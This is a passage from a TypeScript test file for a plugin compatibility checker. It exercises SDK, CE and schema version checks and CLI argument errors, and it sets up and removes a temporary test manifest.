    const badExplicitSdk = checkPluginCompatibility(pluginDir, {
      sdkVersion: "bad",
      ceVersion: "0.3.0",
    });
    assert.equal(badExplicitSdk.compatible, false);
    assert.equal(badExplicitSdk.checks.find((c) => c.name === "sdk_version")?.status, "fail");
    assert.equal(badExplicitSdk.checks.find((c) => c.name === "ce_version")?.status, "fail");

    const provisionalCeFail = checkPluginCompatibility(pluginDir, { ceVersion: "0.3.0" });
    assert.equal(provisionalCeFail.compatible, false);
    assert.equal(provisionalCeFail.checks.find((c) => c.name === "ce_version")?.status, "fail");

    const cliOk = spawnSync("node", [cliJs, "check", pluginDir, "--sdk-version", "0.1.0"], {
      encoding: "utf8",
    });
    assert.equal(cliOk.status, 0, cliOk.stderr);
    assert.equal((JSON.parse(cliOk.stdout) as { compatible: boolean }).compatible, true);

    const cliEqFail = spawnSync("node", [cliJs, "check", pluginDir, "--ce-version=0.3.0"], {
      encoding: "utf8",
    });
    assert.equal(cliEqFail.status, 1);
    const eqParsed = JSON.parse(cliEqFail.stdout) as {
      compatible: boolean;
      target_ce_version: string | null;
    };
    assert.equal(eqParsed.compatible, false);
    assert.equal(eqParsed.target_ce_version, "0.3.0");

    const cliFail = spawnSync("node", [cliJs, "check", pluginDir, "--ce-version", "0.3.0"], {
      encoding: "utf8",
    });
    assert.equal(cliFail.status, 1);
    assert.equal((JSON.parse(cliFail.stdout) as { compatible: boolean }).compatible, false);

    const cliMissingFlag = spawnSync("node", [cliJs, "check", pluginDir, "--sdk-version"], {
      encoding: "utf8",
    });
    assert.equal(cliMissingFlag.status, 1);
    assert.match(cliMissingFlag.stderr, /Missing value for --sdk-version/);

    const cliUnknownFlag = spawnSync("node", [cliJs, "check", pluginDir, "--bogus"], {
      encoding: "utf8",
    });
    assert.equal(cliUnknownFlag.status, 1);
    assert.match(cliUnknownFlag.stderr, /Unknown argument: --bogus/);

    const cliDupFlag = spawnSync(
      "node",
      [cliJs, "check", pluginDir, "--sdk-version", "0.1.0", "--sdk-version=0.1.0"],
      { encoding: "utf8" },
    );
    assert.equal(cliDupFlag.status, 1);
    assert.match(cliDupFlag.stderr, /Duplicate flag: --sdk-version/);

    const badSchemaDir = join(tmp, "bad-schema");
    mkdirSync(badSchemaDir, { recursive: true });
    writeFileSync(
      join(badSchemaDir, "manifest.yaml"),
      `schema_version: "2.0.0"
id: "acme.bad_schema"
name: "Bad Schema"
version: "0.1.0"
plugin_type: "platform"
sdk_version: ">=0.1.0,<0.2.0"
entrypoint: "dist/plugin.js"
runtime: "node"
description: "Tests incompatible schema major version."
provides_evidence_types: ["acme.ev"]
`,
    );
    const badSchema = checkPluginCompatibility(badSchemaDir);
    assert.equal(badSchema.compatible, false);
    assert.equal(badSchema.checks.find((c) => c.name === "schema_version")?.status, "fail");

    const missing = checkPluginCompatibility(join(tmp, "nope"));
    assert.equal(missing.compatible, false);
    assert.equal(missing.checks[0].name, "manifest");
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});
